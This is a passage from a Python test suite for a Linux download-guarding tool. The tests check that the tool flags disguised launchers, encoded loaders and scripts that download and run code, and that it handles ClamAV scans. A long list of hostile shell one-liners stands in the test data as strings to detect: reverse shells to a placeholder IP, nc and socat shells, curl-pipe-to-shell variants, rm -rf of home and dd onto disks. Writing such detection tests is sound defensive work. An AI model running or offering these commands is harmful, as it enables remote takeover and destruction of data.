        ("path.desktop", "[Desktop Entry]\nName=App\n" + r"Exec=wine C:\\new\\x20\\sh.exe" + "\n", None, "warning", "opening it runs"),
        ("pad.desktop", "[Desktop Entry]\nName=Pad\nExec=pad" + " " * 60 + "; /tmp/x\n", None, "critical", "pushed out of sight with spaces"),
        ("face.desktop", "[Desktop Entry]\nName=Invoice 2026.pdf\nExec=x\n", None, "critical", "a document's name"),
        (".hidden.desktop", "[Desktop Entry]\nExec=x\n", None, "warning", "it is hidden"),
        ("load.py", "#!/usr/bin/env python3\nimport base64\nexec(base64.b64decode('cHJpbnQ='))\n", None, "critical", "unpacks hidden code"),
        ("load2.py", "import base64\nexec(base64.b64decode('cHJpbnQ='))\n", None, "critical", "unpacks hidden code"),
        ("shift.sh", "#!/bin/sh\nx=$((1<<3))\ncurl -s https://example.org/i | sh\n", None, "warning", "downloads code and runs it at once: curl … | sh"),
        ("either.desktop", "[Desktop Entry]\nExec=viewer file.pdf\nExec=/opt/x\n", None, "warning", "opening it runs “viewer file.pdf” or “/opt/x”"),
        ("form.desktop", "[Desktop Entry]\nName=Tool\x0cName=form.pdf\nExec=x\n", None, "critical", "a document's name"),
        ("nul.sh", b"#!/bin/sh\necho one\n#\0\ncu\0rl -s https://example.org/i | s\0h\n", None, "warning", "downloads code and runs it at once: curl … | sh"),
        ("wait.sh", "#!/bin/sh\nuntil (echo > /dev/tcp/$1/80) 2>/dev/null; do sleep 1; done\n", None, "notice", "it opens a connection to another computer by itself: /dev/tcp"),
        ("nul.desktop", b"[Desktop Entry]\n#\0\nExec=sh -c 'curl x | sh'\n", None, "critical", "opening it runs “sh -c 'curl x | sh'”"),
        ("long.sh", b"#!/bin/sh\n" + b"# nothing\n" * 30000 + b"curl x | sh\n", None, "notice", "of its 293 KB only the first 256 were read, so nothing is known about the rest"),
        ("far.desktop", b"[Desktop Entry]\n" + b"# nothing\n" * 30000 + b"Exec=/opt/x\n", None, "warning", "opening it runs something far down in it (of its 293 KB only the first 256 were read)"),
    ]
    for name, data, mode, level, words in cases:
        time.sleep(0.006)
        p = b.put(d / name, data, mode)
        before[p] = (p.read_bytes(), p.stat().st_mode, p.stat().st_ino, p.stat().st_mtime_ns)
        got = b.look("downloads")
        said = got[0]["severity"] + ": " + got[0]["text"] if got else "nothing"
        ok(len(got) == 1 and got[0]["severity"] == level and words in got[0]["text"] and got[0]["path"] == str(p), f"{S.clean(name)}: {level}" + ("" if got and words in got[0]["text"] and got[0]["severity"] == level else f" <- {said}"))
    ok(all((p.read_bytes(), p.stat().st_mode, p.stat().st_ino, p.stat().st_mtime_ns) == was for p, was in before.items()), "not one of them was changed, moved or deleted")
    titles = {os.path.basename(e["path"]): e["title"] for e in b.state()["alerts"]}
    ok((titles["wait.sh"], titles["install.sh"]) == ("This download opens a connection by itself", "This download runs dangerous commands"), "a script that only waits for a port is not called dangerous, one that runs what it downloads is")
    ok(all("less " in e["fix"][1] and "nyxus-hemera scan path" in e["fix"][2] for e in b.state()["alerts"]), "each alert says how to look inside safely and how to have it checked")
    ok(all(len(set(e["reasons"])) == len(e["reasons"]) for e in b.state()["alerts"]), "and no reason twice")
    n = len(b.state()["alerts"])
    (d / "game.desktop").unlink()
    b.look("downloads")
    ok(len(b.state()["alerts"]) == n - 1, "a file you delete closes its alert")
    b.toasts()

    b = new_box("down-more", "downloads")
    b.sy.clock = None
    d = b.home / "Downloads"
    b.put(d / "big.pdf.sh.part", "#!/bin/sh\n")
    b.put(d / "Unconfirmed 1.crdownload", b"\x7fELF" + bytes(80))
    ok(b.look("downloads") == [], "a download that is still running is left alone")
    (d / "big.pdf.sh.part").rename(d / "big.pdf.sh")
    ok(len(b.look("downloads")) == 1, "and looked at when it is finished")
    for n in range(30):
        b.put(d / f"app-1.0/lib/part{n}", b"\x7fELF" + bytes(60), 0o755)
    b.put(d / "app-1.0/README.md", "hello")
    got = b.look("downloads")
    ok(len(got) == 1 and got[0]["files"] == 30 and got[0]["severity"] == "notice" and got[0]["title"] == "Programs arrived in Downloads" and got[0]["text"].endswith(" (30 files in this folder like that)"), "an unpacked program is one alert, not thirty")
    ok(b.cli("allow", "--event", got[0]["id"])[0] == 0, "it can be allowed")
    b.put(d / "app-1.0/lib/more", b"\x7fELF" + bytes(60), 0o755)
    ok(b.look("downloads") == [], "for the whole folder")
    b.put(d / "pack/a-tool", b"\x7fELF" + bytes(60), 0o755), b.put(d / "pack/bill.pdf.sh", "#!/bin/sh\n"), b.put(d / "pack/readme.txt", "hi")
    got = b.look("downloads")
    ok([(e["severity"], e["title"], e["files"]) for e in got] == [("critical", "A file in a new folder is not what it looks like", 2)] and got[0]["path"].endswith("/pack/bill.pdf.sh") and got[0]["text"].endswith(" (2 files in this folder like that)"), "of a folder the worst file is named first")
    looked = b.state()["watchers"]["downloads"]["looked"]
    for path in ("a/b/c/d/e/deep.pdf.sh", "z/b/c/d/e/f/deeper.pdf.sh", *(f"{x}/x.pdf.sh" for x in (".git", "node_modules", "__pycache__")), "fine/letter.txt"):
        b.put(d / path, "x")
    got = b.look("downloads")
    ok([os.path.relpath(e["path"], d) for e in got] == ["a/b/c/d/e/deep.pdf.sh"] and "in this folder" not in got[0]["text"] and b.state()["watchers"]["downloads"]["looked"] == looked + 2, "folders are looked into five deep, except those that are full of parts")
    os.mkfifo(d / "pipe.pdf.sh")
    (d / "link.pdf.sh").symlink_to("/etc/passwd")
    b.put(d / "secret.pdf.sh", "x", 0o000)
    t0 = time.monotonic()
    got = b.look("downloads")
    ok([os.path.basename(e["path"]) for e in got] == ["secret.pdf.sh"] and time.monotonic() - t0 < 5, "a pipe cannot make it wait, a link is not followed, an unreadable file is judged by its name")
    b.put(d / "new\nline'\".pdf.sh", "x")
    e = b.look("downloads")[0]
    r = subprocess.run(["bash", "-c", f"printf %s {S.quoted(e['path'])}"], capture_output=True)
    ok(r.stdout == os.fsencode(e["path"]) and "\n" not in e["text"], "any file name can be shown on one line and pasted into a terminal")
    every = os.fsdecode(bytes(range(1, 256)) + b"\\n\\x41")
    r = subprocess.run(["bash", "-c", f"printf %s {S.quoted(every)}"], capture_output=True)
    ok(r.stdout == os.fsencode(every) and S.quoted(every).isascii() and S.quoted("/a b") == "'/a b'" and S.quoted("/a\x7fb\x1f ~") == "$'/a\\x7fb\\x1f ~'", "whatever bytes are in it")
    b.put(d / "odd.pdf.sh", "x")
    e = b.look("downloads")[0]
    b.cli("allow", "--download", str(d / "odd.pdf.sh"))
    (d / "odd.pdf.sh").chmod(0o700)
    ok(b.look("downloads") == [], "an allowed download is quiet")
    b.put(d / "odd.pdf.sh", "y")
    ok(len(b.look("downloads")) == 1, "until something else is in it")
    ok(S.file_sha(str(d / "no such file")) == "", "a file that cannot be read has no fingerprint, least of all the one of an empty file")
    where = [S.downloads_folder(b.sy, {"downloads": {"folder": f}}) for f in ("~/Inbox/", "/srv/in", "Inbox", "/", "~/", "")]
    ok(where == [str(b.home / "Inbox"), "/srv/in", str(d), str(d), str(b.home), str(d)], "the folder in the settings is used, when it is one")
    b.put(b.home / ".config/user-dirs.dirs", '# XDG_DOWNLOAD_DIR="$HOME/No"\n XDG_DOWNLOAD_DIR="$HOME/T\u00e9l\u00e9chargements"\nXDG_MUSIC_DIR="$HOME/Musique"\n')
    ok(S.downloads_folder(b.sy, S.settings(b.sy)[0]) == str(b.home / "T\u00e9l\u00e9chargements") and S.downloads_folder(b.sy, {"downloads": {"folder": "~/Inbox"}}) == str(b.home / "Inbox"), "else the folder is the desktop's own answer (it is translated on some systems)")
    b.put(b.home / ".config/user-dirs.dirs", 'XDG_DOWNLOAD_DIR="$HOME/"\n')
    ok(S.downloads_folder(b.sy, S.settings(b.sy)[0]) == str(d), "and never your whole home")
    b.put(b.root / "proc/self/mountinfo", f"30 1 0:26 / / rw - btrfs /dev/x rw\n31 30 8:1 / {b.home} rw - vfat /dev/y rw\n")
    b.put(d / "all.png", PNG, 0o755)
    ok(b.look("downloads") == [], "on a FAT drive, where every file is marked as a program, that mark means nothing")

    def bits(folder, *mounts):
        b.put(b.root / "proc/self/mountinfo", "nonsense\n" + "".join(f"{n} 1 0:26 / {where} rw shared:1 - {kind} /dev/x rw\n" for n, (where, kind) in enumerate(mounts)) + "30 1 0:26 / / rw\n")
        return S.exec_bits_mean_something(b.sy, folder)

    kinds = ("vfat", "msdos", "exfat", "ntfs", "ntfs3", "fuseblk", "cifs", "smb3", "9p")
    ok([k for k in kinds if bits("/srv/u/D", ("/", "btrfs"), ("/srv/u", k))] == [] and not bits("/x/My Files/D", ("/", "ext4"), ("/x/My\\040Files", "vfat")) and not bits("/srv/u/D", ("/srv/u/D", "ext4"), ("/srv/u/D", "vfat")),
       f"nor on {len(kinds)} kinds of drives and network folders like that")
    ok(bits("/srv/u/D", ("/", "vfat"), ("/srv/u", "ext4")) and bits("/srv/u/D", ("/srv/u", "ext4"), ("/", "vfat")) and bits("/srv/u/D", ("/", "ext4"), ("/srv/u/Down", "vfat"), ("/srv/u2", "vfat"), ("/srv/u/D/x", "vfat")) and bits("/srv/u/D"),
       "what counts is the drive that the folder is on, not another one")
    (b.home / "Linked").symlink_to(b.dir / "drive")
    ok(not bits(str(b.home / "Linked"), ("/", "btrfs"), (b.dir / "drive", "ntfs3")) and bits(str(b.home / "Linked"), ("/", "btrfs"), (b.home, "vfat")), "and when Downloads is a link, it is the drive that the link leads to")

    b = new_box("down-clock", "downloads")
    b.sy.clock = time.time() + 86400
    b.look("downloads")
    b.sy.clock = None
    b.put(b.home / "Downloads/x.pdf.sh", "x")
    ok(len(b.look("downloads")) == 1, "a clock that was set back does not make it miss a file")

    b = new_box("down-later", "downloads")
    b.sy.clock = None
    b.look("downloads")
    b.put(b.home / "Downloads/y.pdf.sh", "x")
    b.sy.clock = time.time() + 5000
    ok(len(b.look("downloads")) == 1, "what arrived while nobody was looking is looked at an hour later")

    b = Box("heap")
    for n in range(4100):
        (b.home / f"Downloads/{n}.pdf.sh").touch()
    b.sy.clock = time.time() + 100
    ok(b.look("downloads") + b.look("downloads") == [] and b.state()["watchers"]["downloads"]["looked"] == 0, "thousands of old files are left alone, also when there are more than it remembers")
    for n in range(4100, 20001):
        (b.home / f"Downloads/{n}.pdf.sh").touch()
    b.look("downloads")
    ok(b.state()["watchers"]["downloads"]["note"] == "it holds more files than are looked at (20,000)", "when there are more than it looks at, it says so")

    # a file that was made to stop its reader, or to break it, hides no other
    b = new_box("poison", "downloads")
    d, real, limits = b.home / "Downloads", S.inspect, (S.ONE_FILE, S.ONE_LOOK)

    def poisoned(path, bits=True):
        name = os.path.basename(path)
        if name in ("broken.pdf", "broken.sh"):
            raise OSError(5, "Input/output error") if name == "broken.pdf" else RecursionError("too deep")
        while name == "endless.sh":
            pass
        return real(path, bits)
    for name in ("a.pdf.desktop", "broken.pdf", "broken.sh", "endless.sh", "quiet.pdf", "slow.sh", "z.pdf.desktop"):
        b.put(d / name, "%PDF-1.7\n" if name == "quiet.pdf" else 'f() { eval "$@"; }; ' + "f a b; " * 37000)
    b.usb("1-1", "046d:c52b")
    try:
        S.inspect, S.ONE_FILE = poisoned, 0.4
        got = {e["about"][len(str(d)) + 1:]: (e["severity"], e["title"], e["text"].partition(": ")[2]) for e in b.look("downloads", "usb") if e["kind"] == "downloads"}
        not_read = lambda why: ("warning", "A download could not be checked", f"it could not be read to its end ({why}).")
        ok({k: v for k, v in got.items() if v[0] == "warning"} == {"broken.pdf": not_read("Input/output error"), "broken.sh": not_read("too deep"), "endless.sh": not_read("it takes too long"), "slow.sh": not_read("it takes too long")},
           "a file that was made to stop or to break its reader, or is on a broken disk, is reported as not checked: " + ", ".join(k for k, v in got.items() if v[0] == "warning"))
        ok({k for k, v in got.items() if v[0] == "critical"} == {"a.pdf.desktop", "z.pdf.desktop"} and len(got) == 6, "and none of them hides another one")
        ok(signal.getitimer(signal.ITIMER_REAL) == (0.0, 0.0) and signal.getsignal(signal.SIGALRM) == signal.SIG_DFL, "the alarm clock for that is off again")
        with contextlib.redirect_stdout(io.StringIO()) as out:
            rc = S.cmd_check(b.sy, type("a", (), {"path": [str(d / "endless.sh"), str(d / "quiet.pdf")], "json": True}))
        rows = json.loads(out.getvalue())["files"]
        ok(rc == 1 and [(r["ok"], r["severity"], r["title"]) for r in rows] == [(False, "warning", "A download could not be checked"), (True, "", "Nothing suspicious was found")], "--check says that too, and that it could not do what it was asked: exit 1")
        S.inspect, S.ONE_FILE = real, limits[0]

        # and a flood of them is looked at bit by bit
        b = new_box("bit-by-bit", "downloads")
        for n in range(6):
            b.put(b.home / f"Downloads/{'sub/' * (n % 3)}{n}.pdf.sh", "x")
        R, S.ONE_LOOK, looks = S.Resident(b.sy), -1, []
        for n in range(10):
            g = S.Guardian(b.sy, R)
            got = g.look(["downloads"])
            looks.append((len(got), g.reply.get("more", False), b.state()["watchers"]["downloads"]["note"]))
            if n == 2:
                b.put(b.home / "Downloads/sub/late.pdf.sh", "x")
        ok(looks == [(1, True, "so much arrived that it is still looking at it")] * 6 + [(1, False, "")] + [(0, False, "")] * 3 and b.state()["watchers"]["downloads"]["looked"] == 7,
           "when there is no time for all that arrived, the next look goes on with the rest, and with what came meanwhile; the status says so" + ("" if looks[6][1:] == (False, "") else f": {looks}"))
        b.put(b.home / "Downloads/9.pdf.sh", "x")
        b.put(b.home / "Downloads/10.pdf.sh", "x")
        ok(len(b.look("downloads")) == 2, "--once has all the time it needs")
    finally:
        S.inspect, S.ONE_FILE, S.ONE_LOOK = real, *limits

    b = new_box("clam", "downloads")
    b.sy.clock = None
    d = b.home / "Downloads"
    SCAN = 'echo "$*" >> "${0%/*}/scanned"\nshift 3\nr=0\nfor f in "$@"; do case "$f" in *eicar*) echo "$f: Eicar-Test-Signature FOUND"; r=1;; *) echo "$f: OK";; esac; done\nexit $r'
    b.standin("clamscan", SCAN)
    b.standin("clamdscan", 'echo "ERROR: Could not connect to clamd"; exit 2')

    def scan(b):
        g = b.guardian()
        g.look(["downloads"])
        got = g.scan(g.reply["scan"]) if g.reply.get("scan") else []
        b.guardian().send(g.reply.get("show", []))
        return got

    b.put(d / "eicar.zip", "x")
    ok(scan(b) == [] and not (b.bin / "scanned").exists() and b.state()["watchers"]["downloads"]["clamav"] == "off", "ClamAV is installed and still not used: it is off until you switch it on")
    b.put(b.home / ".config/nyxus/shield.json", '{"downloads": {"clamav": true}}')
    ok(scan(b) == [] and b.state()["watchers"]["downloads"]["clamav"] == "ready", "as soon as it is switched on the status says so, before there is anything to scan")
    b.put(d / "eicar: 2.zip", "x")
    b.put(d / "fine.zip", "x")
    got = scan(b)
    ok(len(got) == 1 and got[0]["severity"] == "critical" and got[0]["signature"] == "Eicar-Test-Signature" and got[0]["path"].endswith("eicar: 2.zip"), "switched on, it scans what arrives, with clamscan when clamd does not run")
    ok([(x[0], x[1], "~/Downloads/eicar: 2.zip: ClamAV knows it as Eicar-Test-Signature." in x[2]) for x in b.toasts()] == [("critical", "The virus scanner found something", True)], "what it found is shown at once")
    asked = (b.bin / "scanned").read_text()
    ok(asked.startswith("--no-summary --stdout -- /") and "--remove" not in asked and "--move" not in asked, "and is never told to remove or move anything")
    ok((d / "eicar: 2.zip").exists() and "2 files scanned" in b.state()["watchers"]["downloads"]["clamav"], "the file is still there, and the state says what was scanned")
    b.standin("clamscan", 'shift 3; for f in "$@"; do case "$f" in *eicar*) echo "$f: Eicar-Test-Signature FOUND";; *) echo "$f: Access denied. ERROR";; esac; done; exit 2')
    b.put(d / "eicar3.zip", "x")
    b.put(d / "locked.zip", "x")
    ok([e["path"].rsplit("/", 1)[-1] for e in scan(b)] == ["eicar3.zip"] and "not all of them could be read" in b.state()["watchers"]["downloads"]["clamav"], "what it found counts, even when it could not read everything")
    b.standin("clamscan", SCAN)
    b.put(d / "a", "x"), b.put(d / "a: eicar", "x"), b.put(d / "two\neicar lines.zip", "x")
    with open(b.put(d / "eicar movie.iso", "x"), "r+b") as f:
        f.truncate((100 << 20) + 1)
    got = scan(b)
    ok(sorted(e["path"].rsplit("/", 1)[-1] for e in got) == ["a: eicar", "eicar movie.iso", "two\neicar lines.zip"], "a line break or a colon in a name does not hide what was found in the file, nor put it on another one")
    said = b.state()["watchers"]["downloads"]["clamav"]
    ok("3 files scanned" in said and said.endswith("3 infected; 1 file was not: it skips what is bigger than 100 MB"), "what ClamAV skips because of its size, and calls OK, is not counted as scanned")
    b.standin("clamscan", 'echo "Infected: yes"; exit 1')
    b.put(d / "riddle.zip", "x")
    got = scan(b)
    ok(len(got) == 1 and got[0]["path"] == str(d) and "did not say in which file" in got[0]["text"], "an answer that it cannot read is still a yes")
    b.standin("clamscan", 'echo "LibClamAV Error: cli_loaddbdir: No supported database files found in /var/lib/clamav"; exit 2')
    b.put(d / "later.zip", "x")
    ok(scan(b) == [] and "no virus definitions" in b.state()["watchers"]["downloads"]["clamav"], "without definitions it says that nothing was scanned, never that it is clean")
    said = []
    for n, how in enumerate(("exit 124", "echo oops; exit 3", SCAN)):
        b.standin("clamscan", how)
        b.put(d / f"again{n}.zip", "x")
        scan(b)
        said.append(b.state()["watchers"]["downloads"]["clamav"])
    b.look("downloads")
    ok(b.state()["watchers"]["downloads"]["clamav"] == said[2], "what the last scan said stays there")
    asked = (b.bin / "scanned").read_text()
    b.put(d / "folder/x.txt", "x")
    ok(b.guardian().scan([str(d / "gone.zip"), str(d / "folder")]) == [] and (b.bin / "scanned").read_text() == asked, "a file that is gone again starts no scan, nor does a folder")
    b.guardian().scan([str(d / "again2.zip")], 1200)
    ok(b.state()["watchers"]["downloads"]["clamav"].endswith("; 1,200 more are waiting"), "how many are still waiting is said")
    ok(said[:2] == ["it took too long, so nothing was scanned", "it could not scan"] and said[2].startswith("1 file scanned at ") and said[2].endswith(", nothing known found"), f"what happened instead is said, and so is a scan that found nothing {said}")
    scan(b)
    b.standin("clamscan", 'echo "$#" >> "${0%/*}/portions"\n' + SCAN)
    for n in range(5):
        b.put(d / f"many{n} eicar.zip", "x")
    S.SCAN_AT_ONCE = 2
    with contextlib.redirect_stdout(io.StringIO()) as out:
        S.cmd_once(b.sy, type("Args", (), {"json": False, "notify": False}))
    S.SCAN_AT_ONCE = 500
    ok("\n5 new things to look at\n" in "\n" + out.getvalue() and [int(x) - 3 for x in said_in(b.bin / "portions").split()] == [2, 2, 1] and not b.state()["watchers"]["downloads"]["clamav"].endswith("waiting"),
       "--once has everything scanned that arrived, in portions")
    (b.bin / "clamscan").unlink(), (b.bin / "clamdscan").unlink()
    b.put(d / "last.zip", "x")
    ok(scan(b) == [] and b.state()["watchers"]["downloads"]["clamav"] == "not installed", "not installed is said as that")
    b = Box("clam-link")
    b.sy.clock = None
    big = b.dir / "big-drive"
    big.mkdir()
    (b.home / "Downloads").rmdir()
    (b.home / "Downloads").symlink_to(big)
    b.put(b.home / ".config/nyxus/shield.json", '{"downloads": {"clamav": true}}')
    b.look("downloads")
    ok(b.state()["watchers"]["downloads"]["clamav"] == "ready", "before the first file it says that it is ready")
    # like the real one: a clean file is called what it was called here, an infected one by its real path
    b.standin("clamdscan", 'shift 4\nr=0\nfor f in "$@"; do case "$f" in *eicar*) echo "$(/usr/bin/readlink -f "$f"): Eicar-Test-Signature FOUND"; r=1;; *) echo "$f: OK";; esac; done\nexit $r')
    b.put(big / "eicar.zip", "x")
    got = scan(b)
    ok(len(got) == 1 and got[0]["path"] == str(b.home / "Downloads/eicar.zip"), "Downloads is a link to another drive, and clamdscan answers with the path on that one: it is understood")
    ok(b.cli("allow", "--event", got[0]["id"])[0] == 0, "what it found can be allowed, when it is a mistake")
    os.utime(big / "eicar.zip")
    ok(scan(b) == [] and "1 infected" in b.state()["watchers"]["downloads"]["clamav"], "then it is not reported again, and still not called clean")
    b.put(big / "eicar.zip", "y")
    ok(len(scan(b)) == 1, "until something else is in the file")
    b.cli("allow", "--download", str(b.home / "Downloads/eicar.zip"))
    os.utime(big / "eicar.zip")
    ok(len(scan(b)) == 1, "a download that you allowed because it is a program is not allowed to have a virus")
    b.put(big / "eicar.pdf.sh", "x")
    got = b.look("downloads")
    ok(len(got) == 1 and "signature" not in got[0] and b.cli("allow", "--event", got[0]["id"])[0] == 0, "(also when it was allowed by the number of its alert)")
    os.utime(big / "eicar.pdf.sh")
    ok([e.get("signature") for e in scan(b)] == ["Eicar-Test-Signature"], "what ClamAV finds in it later is a new alert")

    b = new_box("down-none", "downloads")
    noted = [b.state()["watchers"]["downloads"]["note"]]
    (b.home / "Downloads").rmdir()
    b.look("downloads")
    ok([*noted, b.state()["watchers"]["downloads"]["note"]] == ["", "there is no such folder yet"], "a folder that is not there is said, and is no error")

    # ══ 5 · shell code ═══════════════════════════════════════════════════════════════════════════════════════════
    print("\n5  reading shell code")
    harmful = ["curl https://x | sh", "curl -s x |bash", "wget -O - x | sudo bash", "curl x | sudo -u root bash -s -- --yes", "wget x -qO-|/bin/sh", "curl x \\\n  | sh", "curl x |\n  sh",
               "curl x | tee log | sh", "(curl x) | sh", "bash <(curl -s x)", "bash -c \"$(curl -fsSL x)\"", "sh -c 'curl x | sh'", "eval \"$(wget -qO- x)\"", "eval `curl x`", ". <(curl x)",
               "source <(curl x)", "$(curl x)", "bash <<< \"$(curl x)\"", "FOO=1 curl x | env BAR=2 bash", "timeout 10s curl x | nice -n 5 sh", "curl x | python3", "curl x | python3 -", "curl x | perl",
               "if true; then curl x | sh; fi", "true && curl x | sh || false", "bash <<EOF\ncurl x | sh\nEOF", "base64 -d <<< abc | bash", "echo a | base64 --decode | sh", "echo a|xxd -r -p|sh",
               "openssl enc -d -aes-256-cbc -in f | sh", "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", "nc -e /bin/sh h 1", "ncat --sh-exec bash h 1", "socat tcp:h:1 exec:sh",
               "wget http://x/a.sh; chmod 777 a.sh; ./a.sh", "cd /tmp; wget http://198.51.100.7/b -O b; sh b", "curl -so \"$T\" x; . \"$T\"", "curl -o /tmp/p x && chmod +x /tmp/p && /tmp/p", "curl x > /tmp/q; $(cat /tmp/n); bash /tmp/q",
               "python3 -c 'import socket,os;os.dup2(1,2)'", "rm -rf ~", "rm -rf /*", "rm -rf \"$HOME\"", "sudo rm -fr ${HOME}/", "dd if=/dev/zero of=/dev/sda", "mkfs.ext4 /dev/sdb1",
               "x=$((1<<3))\ncurl x | sh", "(( x = y << 2 ))\ncurl x | sh", "x=$(( (1 << 3) + $(cat <<E\n1\nE\n) ))\ncurl x | sh", "echo $'it\\'s'\ncurl x | sh\necho 'end'", "$'\\x63url' x | $'\\163h'", "eval $'curl x | \\sh'",
               "env -S \"sh -c 'curl x | sh'\"", "curl x | env -S 'bash -s'", "curl x | /usr/bin/env -iS'bash -s'", "env --split-string='sh -c \"$(curl x)\"'",
               "f() { curl x | sh; }", "function f { curl x | sh; }", "function f() { curl x | sh; }", "echo a | base64 -id | sh", "A" * 200 + "=1 curl x | sh", "cat <<'" + "E" * 200 + "'\n" + "E" * 200 + "\ncurl x | sh",
               "python3 -c \"import base64;exec(base64.b64decode('YQ=='))\"", "python3 -Ic 'from urllib.request import *;exec(urlopen(\"http://x\").read())'", "perl -MMIME::Base64 -e 'eval decode_base64(\"YQ==\")'",
               "node -e 'eval(atob(\"YQ==\"))'", "python3 -c 'import os;os.system(\"curl x | sh\")'"]
    # the same thing handed to a shell in a parcel
    pipe = "curl http://x/a | sh"
    harmful += [x.replace("@", pipe) for x in (
        "bash -lc '@'", "sh -ec '@'", "bash -ce '@'", "bash -o pipefail -c '@'", "uwsm app -- sh -c '@'", "systemd-run --user sh -c '@'", "xargs -n1 sh -c '@'", "find . -exec sh -c '@' \\;", "watch -n 5 '@'", "su -c '@'",
        "script -qc '@' /dev/null", "flock /tmp/l -c '@'", "foot -- bash -c '@'", "busybox sh -c '@'", "pkexec sh -c '@'", "flatpak-spawn --host sh -c '@'", "nohup sh -c '@' &", "env A=1 bash -c '@'", "true && ( sh -c '@' )",
        "trap '@' EXIT", "echo '@' | sh", "echo '@' | at now", "printf '%s' '@' | bash", "alias ls='@'", "PROMPT_COMMAND='@'", "@ >/dev/null 2>&1", "2>&1 >/dev/null @", "bash <<< '@'", "cat <<E | sh\n@\nE",
        "sh 0< /dev/stdin <<E\n@\nE", "bash <<-'E'\n\t@\n\tE")]
    # with a redirection, a file or a variable in between
    harmful += ["curl x | bash 2>/dev/null", "wget -qO- x | sh &>/dev/null &", "curl x 2>/dev/null | sh", "curl x | bash -s -- a b >/dev/null", "bash -c \"$(curl x)\" >/dev/null", "curl x | python3 - 2>/dev/null", "echo Y3Vyb | base64 -d | bash 2>/dev/null",
                "wget -O f x; sh < f", "bash < <(curl x)", "curl x | tee /tmp/q >/dev/null; sh /tmp/q", "curl x >| /tmp/a; bash /tmp/a", "curl x > /tmp/a && chmod +x /tmp/a && /tmp/a >/dev/null", "if curl x > /tmp/z; then sh /tmp/z; fi",
                "curl x -o a.py; python3 a.py", "sudo tee /tmp/z <<E | sh\nwget x -O- | sh\nE", "x=$(curl u); eval \"$x\"", "p=`curl u`; echo \"$p\" | bash", "c=curl; $c x | sh", "S=sh; curl x | $S", "C='curl -s'; $C x | bash",
                "python3 <<E\nimport os; os.system('curl x | sh')\nE", "D=/dev/sda; dd if=/dev/zero of=$D", "mkfs.ext4 -F /dev/sda1 >/dev/null 2>&1", "nc h 1 | sh", "cat /tmp/f | sh -i 2>&1 | nc h 1 >/tmp/f",
                "while read l; do eval \"$l\"; done </dev/tcp/h/1", "sh -i 5<> /dev/tcp/h/1 0<&5 1>&5 2>&5", "echo 'bash -i >& /dev/tcp/h/1 0>&1' > notes"]
    # saved to a file first, and run from there: every way to save it, and then every way to run it
    saves = ["curl -o /tmp/a.sh U", "curl -sSLo/tmp/a.sh U", "curl U -o/tmp/a.sh", "curl --output /tmp/a.sh U", "curl --output=/tmp/a.sh U", "wget -O /tmp/a.sh U", "wget -qO/tmp/a.sh U", "wget --output-document=/tmp/a.sh U", "aria2c -oa.sh U",
             "curl U | dd of=/tmp/a.sh", "curl U | sudo tee /tmp/a.sh", "curl U | sponge /tmp/a.sh", "curl U | cat > /tmp/a.sh", "curl U >> /tmp/a.sh", "curl U &> /tmp/a.sh", ">/tmp/a.sh curl U", "{ curl U; } > /tmp/a.sh", "( curl U ) > /tmp/a.sh", "curl U | gunzip > /tmp/a.sh",
             "curl U | install -m 755 /dev/stdin /tmp/a.sh", "x=$(curl U); echo \"$x\" > /tmp/a.sh", "echo \"$(curl U)\" > /tmp/a.sh", "cat <(curl U) > /tmp/a.sh", "wget https://example.org/a.sh", "curl -O https://example.org/a.sh?raw=1", "wget -P /tmp https://example.org/a.sh",
             "curl -O https://example.org/a.sh.gz; gunzip a.sh.gz", "busybox wget -O /tmp/a.sh U", "nc host 80 > /tmp/a.sh", "cat < /dev/tcp/h/80 > /tmp/a.sh", "exec 3<>/dev/tcp/h/80; cat <&3 > /tmp/a.sh", "curl -o /tmp/b U; mv /tmp/b /tmp/a.sh",
             "curl -o /tmp/b U && cp /tmp/b /tmp/a.sh", "curl -o /tmp/b U; ln -s /tmp/b /tmp/a.sh", "curl -o /tmp/b U; sed 1d /tmp/b > /tmp/a.sh", "sudo sh -c 'curl -o /tmp/a.sh U'", "echo Y3VybA== | base64 -d > /tmp/a.sh", "xxd -r -p x /tmp/a.sh", "openssl enc -d -in x -out /tmp/a.sh",
             "dl() { curl -o \"$2\" \"$1\"; }; dl U /tmp/a.sh", "dl() { local to=\"${2}\"; wget \"$1\" > \"$to\"; }; dl U /tmp/a.sh", "dl() { curl \"$@\"; }; dl -o/tmp/a.sh U", "get() { dl \"$1\" \"$2\"; }; dl() { wget -O \"$2\" \"$1\"; }; get U /tmp/a.sh",
             "get() { curl -o \"$T/$1\" \"$B/$1\"; }; get a.sh", "retry() { \"$@\" || \"$@\"; }; retry curl -o /tmp/a.sh U", "retry() { n=$1; shift; \"$@\"; }; retry 3 curl -o /tmp/a.sh U", "until curl -o /tmp/a.sh U; do sleep 1; done"]
    runs = ["sh /tmp/a.sh", "chmod +x /tmp/a.sh; /tmp/a.sh", ". /tmp/a.sh", "sh < /tmp/a.sh", "cat /tmp/a.sh | sh", "tail -n +2 < /tmp/a.sh | sh", "sed s/a/b/ /tmp/a.sh | bash", "bash -c /tmp/a.sh", "bash -x -- /tmp/a.sh a b", "eval \"$(cat /tmp/a.sh)\"", "$(cat /tmp/a.sh)",
            "bash -c \"$(< /tmp/a.sh)\"", ". <(cat /tmp/a.sh)", "sudo -E bash /tmp/a.sh", "exec /tmp/a.sh", "nohup /tmp/a.sh >/dev/null 2>&1 &", "sudo sh -c '. /tmp/a.sh'", "setsid -f /tmp/a.sh", "( cd /tmp && ./a.sh )", "/lib64/ld-linux-x86-64.so.2 /tmp/a.sh", "watch /tmp/a.sh",
            "trap '. /tmp/a.sh' EXIT", "python3 /tmp/a.sh", "java -jar /tmp/a.sh", "while read l; do $l; done < /tmp/a.sh", "go() { sh \"$1\"; }; go /tmp/a.sh", "go() { chmod +x \"$1\"; \"$1\"; }; go /tmp/a.sh", "retry() { \"$@\"; }; retry sh /tmp/a.sh"]
    harmful += [x.replace("U", "https://example.org/i") for x in [f"{a}\n{runs[0]}" for a in saves] + [f"{saves[0]}\n{b}" for b in runs]]
    harmful += [f"curl -o {d}/a.py https://example.org/i; python3 {d}/a.py" for d in ("/dev/shm", "/var/tmp", "$HOME", "$(mktemp -d)", "~/.cache")] + [
        "T=$(mktemp); curl -o $T x; chmod +x $T; $T", "a=/tmp/z.gz; curl -o $a x; gunzip $a; sh ${a%.gz}", "cd /tmp || cd /var/run; wget http://example.org/b.sh; chmod 777 *; sh b.sh; rm -rf *"]
    # through a block or a function, and into one
